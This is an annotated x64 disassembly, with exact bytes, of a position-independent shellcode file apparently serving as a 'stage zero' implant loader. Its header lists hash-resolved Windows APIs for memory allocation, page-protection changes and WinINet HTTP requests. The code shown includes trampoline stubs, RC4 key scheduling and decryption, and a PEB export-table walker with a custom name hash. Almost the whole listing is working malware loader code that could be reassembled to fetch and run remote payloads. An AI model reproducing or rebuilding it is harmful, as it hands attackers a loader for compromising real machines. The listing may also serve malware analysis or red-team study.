; reference disassembly of 30_stage_zero_wait_x64.bin (x64, 16112 bytes)
;==============================================================================
; entry point: 0x00000000
; API resolver: 0x610; module lookup: 0x7d0; name hash: 0x1250
; wait logic: hash load 0x25cd, call 0x2f8a: WaitForSingleObject((HANDLE)-1, 0) [rcx=-1, edx=0, r8d=0] (non-blocking wait variant)
; code range: 0x0000..0x3ed0; trailing data: 0x3ed0..0x3ef0 (32 bytes)
; sha256: 01155438d3b327d74eda479153ea7bb5dbc9087c1f45f708d1e56e43ae0d1ed0
; API hashes observed in this module:
;   0x5775ba57  RtlLookupFunctionEntry
;   0xd811ed97  RtlAllocateHeap
;   0xbc61eedd  NtQueryInformationThread
;   0x4403dbad  RtlUserThreadStart
;   0x97ad5c6a  BaseThreadInitThunk
;   0x7d7f8ad8  RtlInitializeResource
;   0x45fdbaf4  RtlExitUserThread
;   0x7bd7a4ab  WaitForSingleObject
;   0xdf411511  NtAllocateVirtualMemory
;   0xcf5cd418  RtlReAllocateHeap
;   0x96846bc1  LoadLibraryA
;   0x3a8271c1  InternetOpenA
;   0x4d4b1176  InternetConnectA
;   0x815d4594  HttpOpenRequestA
;   0x4e850e9d  InternetSetOptionA
;   0xf4bfe200  HttpAddRequestHeadersA
;   0xec855045  HttpSendRequestA
;   0xf756e153  InternetQueryDataAvailable
;   0x00b95b24  InternetReadFile
;   0xce9b0ac8  InternetCloseHandle
;   0x62cfe28a  CryptStringToBinaryA
;   0x0fd2d2a7  CryptBinaryToStringA
;   0x7cd38ecb  RtlFreeHeap
;   0x5a6ec33a  sprintf
;   0xce1f3910  NtProtectVirtualMemory
;   0x451b6c4c  LdrGetDllHandleEx
;   0x12e6f825  LdrGetProcedureAddress
;   0xfe6e3d5a  [module] kernel32.dll
;   0x6e2a0952  NtFlushInstructionCache
;   0x7718dab0  NtOpenFile
;   0xedc557cd  NtReadFile
;   0xcff37e2f  [module] kernelbase.dll
;   0x56c944ae  [module] ntdll.dll
;==============================================================================
; --- entry point (position independent) ---
00000000: 48 83 ec 10                sub rsp, 0x10
00000004: e8 a7 2f 00 00             call 0x2fb0
00000009: eb 20                      jmp 0x2b
0000000b: eb 08                      jmp 0x15
0000000d: eb 10                      jmp 0x1f
0000000f: eb 0e                      jmp 0x1f
00000011: eb 18                      jmp 0x2b
00000013: eb 22                      jmp 0x37
00000015: 49 89 ca                   mov r10, rcx
00000018: 4c 89 c8                   mov rax, r9
0000001b: ff 64 24 28                jmp qword ptr [rsp + 0x28]
0000001f: 49 89 ca                   mov r10, rcx
00000022: 48 8b 44 24 30             mov rax, qword ptr [rsp + 0x30]
00000027: ff 64 24 38                jmp qword ptr [rsp + 0x38]
0000002b: 49 89 ca                   mov r10, rcx
0000002e: 48 8b 44 24 38             mov rax, qword ptr [rsp + 0x38]
00000033: ff 64 24 40                jmp qword ptr [rsp + 0x40]
00000037: 49 89 ca                   mov r10, rcx
0000003a: 48 8b 44 24 50             mov rax, qword ptr [rsp + 0x50]
0000003f: ff 64 24 58                jmp qword ptr [rsp + 0x58]
00000043: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
0000004d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000050: 48 2b 62 20                sub rsp, qword ptr [rdx + 0x20]
00000054: 49 89 e0                   mov r8, rsp
00000057: 4c 8b 4a 18                mov r9, qword ptr [rdx + 0x18]
0000005b: 4c 8b 52 20                mov r10, qword ptr [rdx + 0x20]
0000005f: 4d 31 db                   xor r11, r11
00000062: e9 07 01 00 00             jmp 0x16e
00000067: 4c 8b 11                   mov r10, qword ptr [rcx]
0000006a: 48 8b 41 08                mov rax, qword ptr [rcx + 8]
0000006e: 48 c1 e0 03                shl rax, 3
00000072: e9 0d 01 00 00             jmp 0x184
00000077: 49 8b 45 10                mov rax, qword ptr [r13 + 0x10]
0000007b: 48 85 c0                   test rax, rax
0000007e: 74 18                      je 0x98
00000080: 48 83 f8 04                cmp rax, 4
00000084: 74 5a                      je 0xe0
00000086: 48 83 f8 01                cmp rax, 1
0000008a: 74 1e                      je 0xaa
0000008c: 48 83 f8 03                cmp rax, 3
00000090: 74 3c                      je 0xce
00000092: 48 83 f8 02                cmp rax, 2
00000096: 74 24                      je 0xbc
00000098: 49 89 5d 10                mov qword ptr [r13 + 0x10], rbx
0000009c: 48 8d 1d 00 00 00 00       lea rbx, [rip]
000000a3: 48 83 eb b1                sub rbx, -0x4f
000000a7: 41 ff e2                   jmp r10
000000aa: 49 89 6d 10                mov qword ptr [r13 + 0x10], rbp
000000ae: 48 8d 2d 00 00 00 00       lea rbp, [rip]
000000b5: 48 83 ed c3                sub rbp, -0x3d
000000b9: 41 ff e2                   jmp r10
000000bc: 49 89 7d 10                mov qword ptr [r13 + 0x10], rdi
000000c0: 48 8d 3d 00 00 00 00       lea rdi, [rip]
000000c7: 48 83 ef d5                sub rdi, -0x2b
000000cb: 41 ff e2                   jmp r10
000000ce: 49 89 75 10                mov qword ptr [r13 + 0x10], rsi
000000d2: 48 8d 35 00 00 00 00       lea rsi, [rip]
000000d9: 48 83 ee e7                sub rsi, -0x19
000000dd: 41 ff e2                   jmp r10
000000e0: 4d 89 65 10                mov qword ptr [r13 + 0x10], r12
000000e4: 4c 8d 25 00 00 00 00       lea r12, [rip]
000000eb: 49 83 ec f9                sub r12, -7
000000ef: 41 ff e2                   jmp r10
000000f2: 49 8b 4d 08                mov rcx, qword ptr [r13 + 8]
000000f6: 48 85 c9                   test rcx, rcx
000000f9: 74 1f                      je 0x11a
000000fb: 48 83 f9 02                cmp rcx, 2
000000ff: 74 25                      je 0x126
00000101: 48 83 f9 04                cmp rcx, 4
00000105: 74 2b                      je 0x132
00000107: 48 83 f9 01                cmp rcx, 1
0000010b: 74 13                      je 0x120
0000010d: 48 83 f9 03                cmp rcx, 3
00000111: 74 19                      je 0x12c
00000113: 49 8b 65 00                mov rsp, qword ptr [r13]
00000117: 41 5d                      pop r13
00000119: c3                         ret
0000011a: 49 8b 5d 10                mov rbx, qword ptr [r13 + 0x10]
0000011e: eb f3                      jmp 0x113
00000120: 49 8b 6d 10                mov rbp, qword ptr [r13 + 0x10]
00000124: eb ed                      jmp 0x113
00000126: 49 8b 7d 10                mov rdi, qword ptr [r13 + 0x10]
0000012a: eb e7                      jmp 0x113
0000012c: 49 8b 75 10                mov rsi, qword ptr [r13 + 0x10]
00000130: eb e1                      jmp 0x113
00000132: 4d 8b 65 10                mov r12, qword ptr [r13 + 0x10]
00000136: eb db                      jmp 0x113
00000138: 41 55                      push r13
0000013a: 49 89 d5                   mov r13, rdx
0000013d: 48 89 22                   mov qword ptr [rdx], rsp
00000140: 48 81 ec 00 04 00 00       sub rsp, 0x400
00000147: 48 31 c0                   xor rax, rax
0000014a: 50                         push rax
0000014b: 48 8b 42 20                mov rax, qword ptr [rdx + 0x20]
0000014f: 48 83 c0 10                add rax, 0x10
00000153: 48 83 e0 0f                and rax, 0xf
00000157: 48 85 c0                   test rax, rax
0000015a: 0f 84 f0 fe ff ff          je 0x50
00000160: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00000164: 58                         pop rax
00000165: 48 31 c0                   xor rax, rax
00000168: 50                         push rax
00000169: e9 e2 fe ff ff             jmp 0x50
0000016e: 4d 39 d3                   cmp r11, r10
00000171: 0f 8d f0 fe ff ff          jge 0x67
00000177: 43 8a 04 19                mov al, byte ptr [r9 + r11]
0000017b: 43 88 04 18                mov byte ptr [r8 + r11], al
0000017f: 49 ff c3                   inc r11
00000182: eb ea                      jmp 0x16e
00000184: 4c 8b 44 01 08             mov r8, qword ptr [rcx + rax + 8]
00000189: 4c 89 04 04                mov qword ptr [rsp + rax], r8
0000018d: 48 83 e8 08                sub rax, 8
00000191: 75 f1                      jne 0x184
00000193: 48 8b 51 18                mov rdx, qword ptr [rcx + 0x18]
00000197: 4c 8b 41 20                mov r8, qword ptr [rcx + 0x20]
0000019b: 4c 8b 49 28                mov r9, qword ptr [rcx + 0x28]
0000019f: 48 8b 49 10                mov rcx, qword ptr [rcx + 0x10]
000001a3: e9 cf fe ff ff             jmp 0x77
000001a8: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000001b0: 55                         push rbp
000001b1: 31 c0                      xor eax, eax
000001b3: 48 89 e5                   mov rbp, rsp
000001b6: 41 55                      push r13
000001b8: 49 89 d5                   mov r13, rdx
000001bb: 41 54                      push r12
000001bd: 57                         push rdi
000001be: 4c 89 cf                   mov rdi, r9
000001c1: 56                         push rsi
000001c2: 44 89 c6                   mov esi, r8d
000001c5: 53                         push rbx
000001c6: 48 89 cb                   mov rbx, rcx
000001c9: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
000001cd: 48 81 ec 20 01 00 00       sub rsp, 0x120
000001d4: 44 8b 4d 30                mov r9d, dword ptr [rbp + 0x30]
000001d8: 4c 8d 64 24 20             lea r12, [rsp + 0x20]
000001dd: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000001e0: 41 88 04 04                mov byte ptr [r12 + rax], al
000001e4: 48 83 c0 01                add rax, 1
000001e8: 48 3d 00 01 00 00          cmp rax, 0x100
000001ee: 75 f0                      jne 0x1e0
000001f0: 4d 89 e3                   mov r11, r12
000001f3: 45 31 c0                   xor r8d, r8d
000001f6: 45 31 d2                   xor r10d, r10d
000001f9: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000200: 44 89 d0                   mov eax, r10d
00000203: 41 0f b6 0b                movzx ecx, byte ptr [r11]
00000207: 41 83 c2 01                add r10d, 1
0000020b: 49 83 c3 01                add r11, 1
0000020f: 99                         cdq
00000210: 41 f7 f9                   idiv r9d
00000213: 48 63 d2                   movsxd rdx, edx
00000216: 0f b6 04 17                movzx eax, byte ptr [rdi + rdx]
0000021a: 01 c8                      add eax, ecx
0000021c: 44 01 c0                   add eax, r8d
0000021f: 44 0f b6 c0                movzx r8d, al
00000223: 0f b6 c0                   movzx eax, al
00000226: 4c 01 e0                   add rax, r12
00000229: 0f b6 10                   movzx edx, byte ptr [rax]
0000022c: 41 88 53 ff                mov byte ptr [r11 - 1], dl
00000230: 88 08                      mov byte ptr [rax], cl
00000232: 41 81 fa 00 01 00 00       cmp r10d, 0x100
00000239: 75 c5                      jne 0x200
0000023b: 41 89 f1                   mov r9d, esi
0000023e: 49 89 d8                   mov r8, rbx
00000241: 4c 89 ea                   mov rdx, r13
00000244: 4c 89 e1                   mov rcx, r12
00000247: e8 14 00 00 00             call 0x260
0000024c: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00000250: 5b                         pop rbx
00000251: 5e                         pop rsi
00000252: 5f                         pop rdi
00000253: 41 5c                      pop r12
00000255: 41 5d                      pop r13
00000257: 5d                         pop rbp
00000258: c3                         ret
00000259: 90                         nop
0000025a: 90                         nop
0000025b: 90                         nop
0000025c: 90                         nop
0000025d: 90                         nop
0000025e: 90                         nop
0000025f: 90                         nop
00000260: 45 85 c9                   test r9d, r9d
00000263: 74 6b                      je 0x2d0
00000265: 41 56                      push r14
00000267: 45 31 db                   xor r11d, r11d
0000026a: 57                         push rdi
0000026b: 41 8d 79 ff                lea edi, [r9 - 1]
0000026f: 56                         push rsi
00000270: 31 f6                      xor esi, esi
00000272: 53                         push rbx
00000273: 31 db                      xor ebx, ebx
00000275: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000278: 8d 46 01                   lea eax, [rsi + 1]
0000027b: 0f b6 f0                   movzx esi, al
0000027e: 0f b6 c0                   movzx eax, al
00000281: 48 01 c8                   add rax, rcx
00000284: 44 0f b6 08                movzx r9d, byte ptr [rax]
00000288: 45 8d 14 19                lea r10d, [r9 + rbx]
0000028c: 41 0f b6 da                movzx ebx, r10b
00000290: 45 0f b6 d2                movzx r10d, r10b
00000294: 49 01 ca                   add r10, rcx
00000297: 45 0f b6 32                movzx r14d, byte ptr [r10]
0000029b: 44 88 30                   mov byte ptr [rax], r14b
0000029e: 45 88 0a                   mov byte ptr [r10], r9b
000002a1: 44 02 08                   add r9b, byte ptr [rax]
000002a4: 45 0f b6 c9                movzx r9d, r9b
000002a8: 42 0f b6 04 09             movzx eax, byte ptr [rcx + r9]
000002ad: 43 32 04 18                xor al, byte ptr [r8 + r11]
000002b1: 42 88 04 1a                mov byte ptr [rdx + r11], al
000002b5: 4c 89 d8                   mov rax, r11
000002b8: 49 83 c3 01                add r11, 1
000002bc: 48 39 f8                   cmp rax, rdi
000002bf: 75 b7                      jne 0x278
000002c1: 5b                         pop rbx
000002c2: 5e                         pop rsi
000002c3: 5f                         pop rdi
000002c4: 41 5e                      pop r14
000002c6: c3                         ret
000002c7: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000002d0: c3                         ret
000002d1: 90                         nop
000002d2: 90                         nop
000002d3: 90                         nop
000002d4: 90                         nop
000002d5: 90                         nop
000002d6: 90                         nop
000002d7: 90                         nop
000002d8: 90                         nop
000002d9: 90                         nop
000002da: 90                         nop
000002db: 90                         nop
000002dc: 90                         nop
000002dd: 90                         nop
000002de: 90                         nop
000002df: 90                         nop
000002e0: 53                         push rbx
000002e1: 45 31 c9                   xor r9d, r9d
000002e4: 48 89 d3                   mov rbx, rdx
000002e7: 45 31 db                   xor r11d, r11d
000002ea: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000002f0: 44 89 c8                   mov eax, r9d
000002f3: 46 0f b6 14 09             movzx r10d, byte ptr [rcx + r9]
000002f8: 99                         cdq
000002f9: 41 f7 f8                   idiv r8d
000002fc: 48 63 d2                   movsxd rdx, edx
000002ff: 0f b6 04 13                movzx eax, byte ptr [rbx + rdx]
00000303: 44 01 d0                   add eax, r10d
00000306: 44 01 d8                   add eax, r11d
00000309: 44 0f b6 d8                movzx r11d, al
0000030d: 0f b6 c0                   movzx eax, al
00000310: 48 01 c8                   add rax, rcx
00000313: 0f b6 10                   movzx edx, byte ptr [rax]
00000316: 42 88 14 09                mov byte ptr [rcx + r9], dl
0000031a: 49 83 c1 01                add r9, 1
0000031e: 44 88 10                   mov byte ptr [rax], r10b
00000321: 49 81 f9 00 01 00 00       cmp r9, 0x100
00000328: 75 c6                      jne 0x2f0
0000032a: 5b                         pop rbx
0000032b: c3                         ret
0000032c: 90                         nop
0000032d: 90                         nop
0000032e: 90                         nop
0000032f: 90                         nop
00000330: 48 63 42 3c                movsxd rax, dword ptr [rdx + 0x3c]
00000334: 41 89 c8                   mov r8d, ecx
00000337: 48 01 c2                   add rdx, rax
0000033a: 0f b7 42 14                movzx eax, word ptr [rdx + 0x14]
0000033e: 48 8d 44 02 18             lea rax, [rdx + rax + 0x18]
00000343: 39 48 14                   cmp dword ptr [rax + 0x14], ecx
00000346: 77 37                      ja 0x37f
00000348: 0f b7 52 06                movzx edx, word ptr [rdx + 6]
0000034c: 66 85 d2                   test dx, dx
0000034f: 74 2b                      je 0x37c
00000351: 83 ea 01                   sub edx, 1
00000354: 0f b7 d2                   movzx edx, dx
00000357: 48 8d 14 92                lea rdx, [rdx + rdx*4]
0000035b: 4c 8d 44 d0 28             lea r8, [rax + rdx*8 + 0x28]
00000360: 8b 50 0c                   mov edx, dword ptr [rax + 0xc]
00000363: 39 ca                      cmp edx, ecx
00000365: 77 0c                      ja 0x373
00000367: 44 8b 48 10                mov r9d, dword ptr [rax + 0x10]
0000036b: 41 01 d1                   add r9d, edx
0000036e: 41 39 c9                   cmp r9d, ecx
00000371: 77 15                      ja 0x388
00000373: 48 83 c0 28                add rax, 0x28
00000377: 49 39 c0                   cmp r8, rax
0000037a: 75 e4                      jne 0x360
0000037c: 45 31 c0                   xor r8d, r8d
0000037f: 44 89 c0                   mov eax, r8d
00000382: c3                         ret
00000383: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000388: 44 8b 40 14                mov r8d, dword ptr [rax + 0x14]
0000038c: 41 29 d0                   sub r8d, edx
0000038f: 41 01 c8                   add r8d, ecx
00000392: 44 89 c0                   mov eax, r8d
00000395: c3                         ret
00000396: 90                         nop
00000397: 90                         nop
00000398: 90                         nop
00000399: 90                         nop
0000039a: 90                         nop
0000039b: 90                         nop
0000039c: 90                         nop
0000039d: 90                         nop
0000039e: 90                         nop
0000039f: 90                         nop
000003a0: 41 54                      push r12
000003a2: 55                         push rbp
000003a3: 57                         push rdi
000003a4: 56                         push rsi
000003a5: 53                         push rbx
000003a6: 48 83 ec 20                sub rsp, 0x20
000003aa: 44 0f b6 64 24 70          movzx r12d, byte ptr [rsp + 0x70]
000003b0: 44 39 0a                   cmp dword ptr [rdx], r9d
000003b3: 0f 87 b7 00 00 00          ja 0x470
000003b9: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000003c2: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000003c6: 48 89 cf                   mov rdi, rcx
000003c9: 48 89 d3                   mov rbx, rdx
000003cc: 4c 89 c5                   mov rbp, r8
000003cf: 44 89 ce                   mov esi, r9d
000003d2: 45 8d 41 01                lea r8d, [r9 + 1]
000003d6: ba 08 00 00 00             mov edx, 8
000003db: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000003df: ff 97 10 01 00 00          call qword ptr [rdi + 0x110]
000003e5: 49 89 c0                   mov r8, rax
000003e8: 8b 03                      mov eax, dword ptr [rbx]
000003ea: 39 c6                      cmp esi, eax
000003ec: 76 2c                      jbe 0x41a
000003ee: 4c 89 c1                   mov rcx, r8
000003f1: eb 16                      jmp 0x409
000003f3: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000003f8: 88 11                      mov byte ptr [rcx], dl
000003fa: 8b 03                      mov eax, dword ptr [rbx]
000003fc: 48 83 c1 01                add rcx, 1
00000400: 83 c0 01                   add eax, 1
00000403: 89 03                      mov dword ptr [rbx], eax
00000405: 39 f0                      cmp eax, esi
00000407: 73 11                      jae 0x41a
00000409: 89 c2                      mov edx, eax
0000040b: 0f b6 54 15 00             movzx edx, byte ptr [rbp + rdx]
00000410: 44 38 e2                   cmp dl, r12b
00000413: 75 e3                      jne 0x3f8
00000415: 83 c0 01                   add eax, 1
00000418: 89 03                      mov dword ptr [rbx], eax
0000041a: 4d 85 c0                   test r8, r8
0000041d: 74 21                      je 0x440
0000041f: 4c 89 c1                   mov rcx, r8
00000422: e8 a9 32 00 00             call 0x36d0
00000427: 48 85 c0                   test rax, rax
0000042a: 74 14                      je 0x440
0000042c: 48 83 c4 20                add rsp, 0x20
00000430: 4c 89 c0                   mov rax, r8
00000433: 5b                         pop rbx
00000434: 5e                         pop rsi
00000435: 5f                         pop rdi
00000436: 5d                         pop rbp
00000437: 41 5c                      pop r12
00000439: c3                         ret
0000043a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000440: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00000449: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
0000044d: 31 d2                      xor edx, edx
0000044f: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00000453: ff 97 20 01 00 00          call qword ptr [rdi + 0x120]
00000459: 48 83 c4 20                add rsp, 0x20
0000045d: 45 31 c0                   xor r8d, r8d
00000460: 5b                         pop rbx
00000461: 4c 89 c0                   mov rax, r8
00000464: 5e                         pop rsi
00000465: 5f                         pop rdi
00000466: 5d                         pop rbp
00000467: 41 5c                      pop r12
00000469: c3                         ret
0000046a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000470: 48 83 c4 20                add rsp, 0x20
00000474: 45 31 c0                   xor r8d, r8d
00000477: 5b                         pop rbx
00000478: 4c 89 c0                   mov rax, r8
0000047b: 5e                         pop rsi
0000047c: 5f                         pop rdi
0000047d: 5d                         pop rbp
0000047e: 41 5c                      pop r12
00000480: c3                         ret
00000481: 90                         nop
00000482: 90                         nop
00000483: 90                         nop
00000484: 90                         nop
00000485: 90                         nop
00000486: 90                         nop
00000487: 90                         nop
00000488: 90                         nop
00000489: 90                         nop
0000048a: 90                         nop
0000048b: 90                         nop
0000048c: 90                         nop
0000048d: 90                         nop
0000048e: 90                         nop
0000048f: 90                         nop
00000490: 8d 41 e0                   lea eax, [rcx - 0x20]
00000493: 80 f9 60                   cmp cl, 0x60
00000496: 0f 46 c1                   cmovbe eax, ecx
00000499: c3                         ret
0000049a: 90                         nop
0000049b: 90                         nop
0000049c: 90                         nop
0000049d: 90                         nop
0000049e: 90                         nop
0000049f: 90                         nop
000004a0: 41 55                      push r13
000004a2: 49 89 d5                   mov r13, rdx
000004a5: 41 54                      push r12
000004a7: 49 89 cc                   mov r12, rcx
000004aa: 4c 89 c1                   mov rcx, r8
000004ad: 55                         push rbp
000004ae: 57                         push rdi
000004af: 31 ff                      xor edi, edi
000004b1: 56                         push rsi
000004b2: 53                         push rbx
000004b3: 4c 89 c3                   mov rbx, r8
000004b6: 48 83 ec 28                sub rsp, 0x28
000004ba: e8 f1 31 00 00             call 0x36b0
000004bf: 48 89 c6                   mov rsi, rax
000004c2: 4d 85 e4                   test r12, r12
000004c5: 74 0a                      je 0x4d1
000004c7: 4c 89 e1                   mov rcx, r12
000004ca: e8 e1 31 00 00             call 0x36b0
000004cf: 89 c7                      mov edi, eax
000004d1: 4d 85 ed                   test r13, r13
000004d4: 0f 84 86 00 00 00          je 0x560
000004da: 4c 89 e9                   mov rcx, r13
000004dd: e8 ce 31 00 00             call 0x36b0
000004e2: 48 89 c5                   mov rbp, rax
000004e5: 8d 04 07                   lea eax, [rdi + rax]
000004e8: 39 c6                      cmp esi, eax
000004ea: 0f 8c 90 00 00 00          jl 0x580
000004f0: 85 ff                      test edi, edi
000004f2: 0f 9f c2                   setg dl
000004f5: 85 ed                      test ebp, ebp
000004f7: 0f 9f c0                   setg al
000004fa: 84 d2                      test dl, dl
000004fc: 0f 84 ae 00 00 00          je 0x5b0
00000502: 84 c0                      test al, al
00000504: 0f 84 a6 00 00 00          je 0x5b0
0000050a: 39 f7                      cmp edi, esi
0000050c: 7f 72                      jg 0x580
0000050e: 4c 89 e2                   mov rdx, r12
00000511: 48 89 d9                   mov rcx, rbx
00000514: e8 e7 31 00 00             call 0x3700
00000519: 48 85 c0                   test rax, rax
0000051c: 74 62                      je 0x580
0000051e: 4c 89 ea                   mov rdx, r13
00000521: 48 89 d9                   mov rcx, rbx
00000524: e8 d7 31 00 00             call 0x3700
00000529: 48 85 c0                   test rax, rax
0000052c: 74 52                      je 0x580
0000052e: 4c 89 e1                   mov rcx, r12
00000531: e8 7a 31 00 00             call 0x36b0
00000536: 48 01 c3                   add rbx, rax
00000539: 49 89 dc                   mov r12, rbx
0000053c: 74 42                      je 0x580
0000053e: 48 89 d9                   mov rcx, rbx
00000541: e8 6a 31 00 00             call 0x36b0
00000546: 39 c5                      cmp ebp, eax
00000548: 7f 36                      jg 0x580
0000054a: 29 e8                      sub eax, ebp
0000054c: 74 32                      je 0x580
0000054e: 48 98                      cdqe
00000550: c6 04 03 00                mov byte ptr [rbx + rax], 0
00000554: eb 2d                      jmp 0x583
00000556: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
00000560: 39 f7                      cmp edi, esi
00000562: 7f 1c                      jg 0x580
00000564: 85 ff                      test edi, edi
00000566: 7e 18                      jle 0x580
00000568: 4c 89 e2                   mov rdx, r12
0000056b: 48 89 d9                   mov rcx, rbx
0000056e: e8 8d 31 00 00             call 0x3700
00000573: 48 85 c0                   test rax, rax
00000576: 75 20                      jne 0x598
00000578: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000580: 45 31 e4                   xor r12d, r12d
00000583: 48 83 c4 28                add rsp, 0x28
00000587: 4c 89 e0                   mov rax, r12
0000058a: 5b                         pop rbx
0000058b: 5e                         pop rsi
0000058c: 5f                         pop rdi
0000058d: 5d                         pop rbp
0000058e: 41 5c                      pop r12
00000590: 41 5d                      pop r13
00000592: c3                         ret
00000593: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000598: 4c 89 e1                   mov rcx, r12
0000059b: e8 10 31 00 00             call 0x36b0
000005a0: 4c 8d 24 03                lea r12, [rbx + rax]
000005a4: eb dd                      jmp 0x583
000005a6: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
000005b0: 39 f7                      cmp edi, esi
000005b2: 7f 04                      jg 0x5b8
000005b4: 84 d2                      test dl, dl
000005b6: 75 b0                      jne 0x568
000005b8: 39 ee                      cmp esi, ebp
000005ba: 7c c4                      jl 0x580
000005bc: 84 c0                      test al, al
000005be: 74 c0                      je 0x580
000005c0: 4c 89 ea                   mov rdx, r13
000005c3: 48 89 d9                   mov rcx, rbx
000005c6: e8 35 31 00 00             call 0x3700
000005cb: 48 85 c0                   test rax, rax
000005ce: 74 b0                      je 0x580
000005d0: 29 ee                      sub esi, ebp
000005d2: 74 ac                      je 0x580
000005d4: 48 63 f6                   movsxd rsi, esi
000005d7: 49 89 dc                   mov r12, rbx
000005da: c6 04 33 00                mov byte ptr [rbx + rsi], 0
000005de: eb a3                      jmp 0x583
000005e0: 89 c8                      mov eax, ecx
000005e2: 83 f0 09                   xor eax, 9
000005e5: 8d 14 08                   lea edx, [rax + rcx]
000005e8: 89 d0                      mov eax, edx
000005ea: c1 e0 0d                   shl eax, 0xd
000005ed: 31 d0                      xor eax, edx
000005ef: 89 c2                      mov edx, eax
000005f1: c1 ea 13                   shr edx, 0x13
000005f4: 01 d0                      add eax, edx
000005f6: c3                         ret
000005f7: 90                         nop
000005f8: 90                         nop
000005f9: 90                         nop
000005fa: 90                         nop
000005fb: 90                         nop
000005fc: 90                         nop
000005fd: 90                         nop
000005fe: 90                         nop
000005ff: 90                         nop
00000600: e9 db ff ff ff             jmp 0x5e0   ; GAS-encoding override (exact bytes)
00000605: 90                         nop
00000606: 90                         nop
00000607: 90                         nop
00000608: 90                         nop
00000609: 90                         nop
0000060a: 90                         nop
0000060b: 90                         nop
0000060c: 90                         nop
0000060d: 90                         nop
0000060e: 90                         nop
0000060f: 90                         nop
; --- API export resolver (PEB export directory walk, custom name hash) ---
00000610: 55                         push rbp
00000611: 48 89 e5                   mov rbp, rsp
00000614: 41 57                      push r15
00000616: 41 56                      push r14
00000618: 41 55                      push r13
0000061a: 41 54                      push r12
0000061c: 4d 89 c4                   mov r12, r8
0000061f: 57                         push rdi
00000620: 56                         push rsi
00000621: 89 d6                      mov esi, edx
00000623: 53                         push rbx
00000624: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00000628: 48 83 ec 50                sub rsp, 0x50
0000062c: 4d 63 68 3c                movsxd r13, dword ptr [r8 + 0x3c]
00000630: 48 89 4d 10                mov qword ptr [rbp + 0x10], rcx
00000634: 4b 8d 44 05 00             lea rax, [r13 + r8]
00000639: 45 31 ed                   xor r13d, r13d
0000063c: 8b 98 88 00 00 00          mov ebx, dword ptr [rax + 0x88]
00000642: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00000647: 4c 01 c3                   add rbx, r8
0000064a: 8b 43 24                   mov eax, dword ptr [rbx + 0x24]
0000064d: 8b 7b 20                   mov edi, dword ptr [rbx + 0x20]
00000650: 89 44 24 2c                mov dword ptr [rsp + 0x2c], eax
00000654: 8b 43 1c                   mov eax, dword ptr [rbx + 0x1c]
00000657: 4c 01 c7                   add rdi, r8
0000065a: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
0000065e: 8b 43 18                   mov eax, dword ptr [rbx + 0x18]
00000661: 85 c0                      test eax, eax
00000663: 75 15                      jne 0x67a
00000665: eb 69                      jmp 0x6d0
00000667: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000670: 41 83 c5 01                add r13d, 1
00000674: 44 39 6b 18                cmp dword ptr [rbx + 0x18], r13d
00000678: 76 56                      jbe 0x6d0
0000067a: 45 89 ef                   mov r15d, r13d
0000067d: 42 8b 0c bf                mov ecx, dword ptr [rdi + r15*4]
00000681: 4e 8d 34 21                lea r14, [rcx + r12]
00000685: 4c 89 f1                   mov rcx, r14
00000688: e8 c3 0b 00 00             call 0x1250
0000068d: 39 f0                      cmp eax, esi
0000068f: 75 df                      jne 0x670
00000691: 8b 4c 24 2c                mov ecx, dword ptr [rsp + 0x2c]
00000695: 4b 8d 04 7c                lea rax, [r12 + r15*2]
00000699: 8b 54 24 28                mov edx, dword ptr [rsp + 0x28]
0000069d: 48 8b 74 24 20             mov rsi, qword ptr [rsp + 0x20]
000006a2: 0f b7 04 08                movzx eax, word ptr [rax + rcx]
000006a6: 49 8d 04 84                lea rax, [r12 + rax*4]
000006aa: 8b 04 10                   mov eax, dword ptr [rax + rdx]
000006ad: 8b 96 88 00 00 00          mov edx, dword ptr [rsi + 0x88]
000006b3: 39 d0                      cmp eax, edx
000006b5: 76 0a                      jbe 0x6c1
000006b7: 03 96 8c 00 00 00          add edx, dword ptr [rsi + 0x8c]
000006bd: 39 d0                      cmp eax, edx
000006bf: 72 27                      jb 0x6e8
000006c1: 4c 01 e0                   add rax, r12
000006c4: eb 0c                      jmp 0x6d2
000006c6: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
000006d0: 31 c0                      xor eax, eax
000006d2: 48 8d 65 c8                lea rsp, [rbp - 0x38]
